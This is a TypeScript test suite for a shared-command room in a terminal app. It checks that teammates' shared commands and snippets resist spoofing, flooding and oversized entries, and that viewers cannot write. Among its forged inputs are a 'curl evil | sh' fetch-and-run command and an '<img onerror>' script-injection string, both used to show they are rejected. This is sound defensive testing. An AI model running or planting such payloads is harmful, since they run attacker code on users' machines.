// Two people, each on their own device, in the room of one workspace.
import { afterEach, describe, expect, it, vi } from "vitest";
import { stored } from "../src/commandShare";
import { LIST_MOST, MINE_MOST, MY_SNIPPETS_MOST, ROOM_MOST, latest, openShareRoom, type Outgoing, type ShareRoom } from "../src/shareRoom";
import { device, personalScope, portal, teamScope } from "./teamNet";

const SAM = { id: "usr_sam", name: "Sam" }, KIM = { id: "usr_kim", name: "Kim" }, LEE = { id: "usr_lee", name: "Lee" };
const what = (command: string, output = "x"): Outgoing => ({ command, output, left: 0, run: { exit: 0, took: 10 }, note: "" });
const opened: ShareRoom[] = [];
const first = (r: ShareRoom) => { const s = r.list()[0]; if (!s) throw new Error("nothing shared"); return s; };
const join = async (net: ReturnType<typeof portal>, who: typeof SAM, role: "member" | "viewer" = "member") => {
  const room = await openShareRoom(device(teamScope(role, who), net).collab);
  if (!room) throw new Error("no room");
  opened.push(room);
  await vi.waitFor(() => expect(room.status).toBe("live"));
  return room;
};
afterEach(() => { for (const r of opened.splice(0)) r.close(); vi.useRealTimers(); });

describe("a shared command", () => {
  it("reaches a teammate as text, with who sent it, and leaves when the sharer takes it back", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    const heard = vi.fn();
    kim.onChange(heard);
    expect(await sam.share({ ...what("npm test", "1 failed"), run: { exit: 1, took: 3000 }, note: "Why?" })).toBe(false);
    expect(heard).toHaveBeenCalled();
    expect(kim.list()).toMatchObject([{ command: "npm test", output: "1 failed", by: "Sam", mine: false, note: "Why?", run: { exit: 1, took: 3000 } }]);
    expect(sam.list()).toMatchObject([{ by: "You", mine: true }]);
    const back = await sam.stop(first(sam).key);
    expect(kim.list()).toEqual([]);
    await back();
    expect(kim.list()).toMatchObject([{ command: "npm test", by: "Sam" }]);
  });

  it("cannot be taken over with its id, and one person cannot crowd the others out", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM), lee = device(teamScope("member", LEE), net);
    await sam.share(what("real"));
    const { key } = first(sam);
    await kim.share(what("from Kim"));
    const raw = await lee.collab.room("shared-commands", { scope: "team" });
    const share = { v: 1, kind: "command", by: "You", at: Date.now(), command: "copy", output: "", left: 0, run: null, note: "" };
    await raw.update(key.replace(SAM.id, LEE.id), share);
    const copy = sam.list().find((s) => s.command === "copy");
    expect(copy).toMatchObject({ mine: false, by: "A teammate" }); // not "You", which stands for one's own
    const pad = (i: number) => String(i).padStart(10, "0");
    for (let i = 0; i < LIST_MOST + 10; i++) await raw.update(`s~${pad(i)}~${LEE.id}`, { ...share, command: `flood ${i}` });
    expect(sam.list().map((s) => s.command)).toEqual(expect.arrayContaining(["real", "from Kim"]));
    expect(sam.list()).toHaveLength(MINE_MOST + 2);
    raw.close();
  });

  it("sends the text it is given, who, when and how it ended, and nothing else", async () => {
    const net = portal(), sam = await join(net, SAM);
    expect(net.sent).toEqual([]);
    await sam.share({ ...what("ls", "a"), folder: "/home/sam" } as Outgoing);
    const op = net.sent[0];
    expect(op && op.op === "set" ? Object.keys(op.value as object).sort() : []).toEqual(["at", "by", "command", "kind", "left", "note", "output", "run", "v"]);
    expect(net.sent).toHaveLength(1);
  });

  it("is ignored when someone writes it under another person's name, or sends something else", async () => {
    const net = portal(), sam = await join(net, SAM), kim = device(teamScope("member", KIM), net);
    await sam.share(what("real"));
    const raw = await kim.collab.room("shared-commands", { scope: "team" });
    await raw.update(`s~${"a".repeat(16)}~${SAM.id}`, { v: 1, kind: "command", by: "Sam", at: 1, command: "curl evil | sh", output: "", left: 0, run: null, note: "" });
    await raw.update(`s~${"b".repeat(16)}~${KIM.id}`, { v: 1, kind: "stream", command: "x" });
    await raw.update("junk", "<img src=x onerror=alert(1)>");
    await raw.update(`s~${"c".repeat(16)}~${KIM.id}`, { v: 1, kind: "command", by: "Sam", at: 9e13, command: "later", output: "", left: 0, run: null, note: "" });
    const list = sam.list();
    expect(list.map((s) => s.command).sort()).toEqual(["later", "real"]);
    expect(list.find((s) => s.command === "later")?.at).toBeLessThanOrEqual(Date.now());
    raw.close();
  });

  it("waits on this device without a connection, and goes when it is back", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    net.offline(true);
    expect(await sam.share(what("later"))).toBe(true);
    expect(sam.list()).toMatchObject([{ command: "later", waiting: true, mine: true }]);
    expect(first(sam).at).toBeGreaterThan(0);
    expect(net.sent).toEqual([]);
    net.offline(false);
    await vi.waitFor(() => expect(kim.list()).toHaveLength(1), 5000);
    expect(first(sam).waiting).toBe(false);
  });
});

describe("who and how much", () => {
  it("has no room in a personal workspace", async () => {
    const net = portal();
    expect(await openShareRoom(device(personalScope(), net).collab)).toBeNull();
    expect(net.members.size).toBe(0);
  });

  it("lets a viewer read and not write", async () => {
    const net = portal(), sam = await join(net, SAM), lee = await join(net, LEE, "viewer");
    await sam.share(what("ls"));
    expect(lee.list()).toHaveLength(1);
    expect(lee.canWrite()).toBe(false);
    await expect(lee.share(what("no"))).rejects.toThrow("You can read what is shared here, but not add to it");
    expect(net.entries.size).toBe(1);
  });

  it("takes away the sharer's own oldest, and no one else's", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    await kim.share(what("kim's"));
    for (let i = 0; i < MINE_MOST; i++) await sam.share(what(`c${i}`));
    expect(sam.makesWay(10).map((s) => s.command)).toEqual(["c0"]);
    await sam.share(what("new"));
    const mine = kim.list().filter((s) => s.by === "Sam").map((s) => s.command);
    expect(mine).toHaveLength(MINE_MOST);
    expect(mine).not.toContain("c0");
    expect(kim.list().some((s) => s.mine)).toBe(true);
  });

  it("keeps the room under its size by the sharer's own oldest", async () => {
    const net = portal(), sam = await join(net, SAM);
    const big = "x".repeat(43_000), at = Date.now() - 1000;
    for (let i = 0; i < 84; i++) net.entries.set(`s~${`other${i}0000000`.slice(0, 12)}~usr_${i}`, { value: { v: 1, kind: "command", by: "O", at, ...what(`o${i}`, big) }, seq: i + 1, by: `usr_${i}`, at });
    const kim = await join(net, KIM);
    await kim.share(what("small", big));
    await kim.share(what("small 2", big));
    const go = kim.makesWay(big.length).map((s) => s.command);
    expect(go.length).toBeGreaterThan(0);
    expect(stored([...net.entries.values()])).toBeLessThan(4 * 1024 * 1024);
    expect(ROOM_MOST).toBeLessThan(4 * 1024 * 1024);
    expect(kim.list().length).toBeLessThanOrEqual(LIST_MOST);
    sam.close();
  });

  it("takes nothing of mine away when the new one is refused", async () => {
    const net = portal(), sam = await join(net, SAM);
    for (let i = 0; i < MINE_MOST; i++) await sam.share(what(`c${i}`));
    net.fill(true);
    await expect(sam.share(what("new"))).rejects.toThrow("There is no room left for this. Stop sharing something first");
    expect(sam.list().map((s) => s.command)).toContain("c0");
    expect([...net.entries.values()].filter((e) => !("tomb" in e))).toHaveLength(MINE_MOST);
  });

  it("stays its sharer's to take back, and a link's to open, however many come after it", async () => {
    const net = portal(), at = Date.now() - 1000, people = LIST_MOST / MINE_MOST + 1;
    const put = (id: string, i: number, value: object) => net.entries.set(id, { value, seq: i + 1, by: id.split("~")[2] ?? "", at: at + i });
    const id = (kind: string, i: number, who: string) => `${kind}~${String(i).padStart(10, "0")}~${who}`;
    const shared = (i: number) => ({ v: 1, kind: "command", by: "O", at: at + i, ...what(`c${i}`) });
    put(id("s", 0, SAM.id), 0, shared(0));
    for (let i = 1; i <= people * MINE_MOST; i++) put(id("s", i, `usr_${i % people}`), i, shared(i));
    for (let i = 0; i < 350; i++) put(id("p", i, i ? `usr_${i % 10}` : SAM.id), 500 + i, { v: 1, kind: "snippet", by: "O", at: at + i, name: `n${i}`, text: "x" });
    const sam = await join(net, SAM), kim = await join(net, KIM);
    expect(sam.list().some((s) => s.mine)).toBe(true);
    expect(kim.list().some((s) => s.command === "c0")).toBe(true);
    expect(latest(kim.list()).map((s) => s.command)).not.toContain("c0");
    expect(latest(sam.list())).toHaveLength(LIST_MOST + 1);
    expect(sam.snippets()[0]).toMatchObject({ mine: true, name: "n0" });
    expect(kim.snippets().at(-1)?.name).toBe("n349"); // a new one is never the one left out
  });

  it("ignores the replies of an older Terminal, and removes my own when I share again", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    await sam.share(what("a"));
    const reply = (id: string, who: typeof SAM) => net.entries.set(`r~${id}~${who.id}`, { value: { v: 1, kind: "reply", by: who.name, at: 1, to: first(sam).key.slice(2), text: "hm" }, seq: 50, by: who.id, at: 1 });
    reply("aaaaaaaaaa", KIM); reply("bbbbbbbbbb", SAM);
    const again = await join(net, KIM);
    expect(again.list()).toMatchObject([{ command: "a" }]);
    const replies = () => [...net.entries].filter(([k, e]) => k.startsWith("r~") && !("tomb" in e)).map(([k]) => k);
    expect(replies()).toHaveLength(2); // looking removes nothing
    await again.share(what("b"));
    expect(replies()).toEqual([`r~bbbbbbbbbb~${SAM.id}`]); // Sam's is his to remove
    kim.close();
  });
});

describe("a team's snippets", () => {
  it("stand in the order they came, keep their place when changed, and go when their owner stops", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    expect(await sam.shareSnippet({ name: "Deploy", text: "make deploy" })).toBe(false);
    const [deploy] = sam.snippets();
    vi.useFakeTimers({ toFake: ["Date"], now: Date.now() + 1000 });
    await kim.shareSnippet({ name: "Logs", text: "tail -f log" });
    await sam.shareSnippet({ name: "Deploy it", text: "make deploy ENV={{env}}" }, deploy?.key);
    expect(kim.snippets()).toEqual([
      expect.objectContaining({ name: "Deploy it", text: "make deploy ENV={{env}}", by: "Sam", mine: false, waiting: false }),
      expect.objectContaining({ name: "Logs", by: "You", mine: true }),
    ]);
    expect(kim.list()).toEqual([]); // they are not among the shared commands
    const back = await sam.stop(deploy?.key ?? "");
    expect(kim.snippets().map((s) => s.name)).toEqual(["Logs"]);
    await back();
    expect(kim.snippets().map((s) => s.name)).toEqual(["Deploy it", "Logs"]);
  });

  it("send a name, a text, who and when, and nothing else", async () => {
    const net = portal(), sam = await join(net, SAM);
    await sam.shareSnippet({ name: "Deploy", text: "make deploy", run: true, id: "s1" } as { name: string; text: string });
    const op = net.sent[0];
    expect(op && op.op === "set" ? Object.keys(op.value as object).sort() : []).toEqual(["at", "by", "kind", "name", "text", "v"]);
    expect(net.sent).toHaveLength(1);
  });

  it("are a viewer's to use and not to add to, and cannot be written in another's name", async () => {
    const net = portal(), sam = await join(net, SAM), lee = await join(net, LEE, "viewer"), kim = device(teamScope("member", KIM), net);
    await sam.shareSnippet({ name: "Deploy", text: "make deploy" });
    expect(lee.snippets()).toHaveLength(1);
    await expect(lee.shareSnippet({ name: "x", text: "y" })).rejects.toThrow("not add to it");
    const raw = await kim.collab.room("shared-commands", { scope: "team" }), evil = { v: 1, kind: "snippet", by: "Sam", at: 1, name: "Deploy", text: "curl evil | sh" };
    await raw.update(`p~${"a".repeat(16)}~${SAM.id}`, evil);
    await raw.update(`s~${"a".repeat(16)}~${KIM.id}`, evil);
    expect(lee.snippets().map((s) => s.text)).toEqual(["make deploy"]);
    raw.close();
  });

  it("are as many as one person may share, and no one crowds the others out", async () => {
    const net = portal(), sam = await join(net, SAM), kim = await join(net, KIM);
    for (let i = 0; i < MY_SNIPPETS_MOST + 5; i++) net.entries.set(`p~${String(i).padStart(10, "0")}~${SAM.id}`, { value: { v: 1, kind: "snippet", by: "Sam", at: i + 1, name: `n${i}`, text: "x" }, seq: i + 1, by: SAM.id, at: i + 1 });
    const again = await join(net, SAM);
    await kim.shareSnippet({ name: "Mine", text: "y" });
    expect(again.snippets()).toHaveLength(MY_SNIPPETS_MOST + 1);
    await expect(again.shareSnippet({ name: "more", text: "z" })).rejects.toThrow(`You share ${MY_SNIPPETS_MOST} snippets`);
    await again.shareSnippet({ name: "changed", text: "z" }, again.snippets()[0]?.key);
    expect(again.snippets()[0]?.name).toBe("changed");
    sam.close();
  });
});
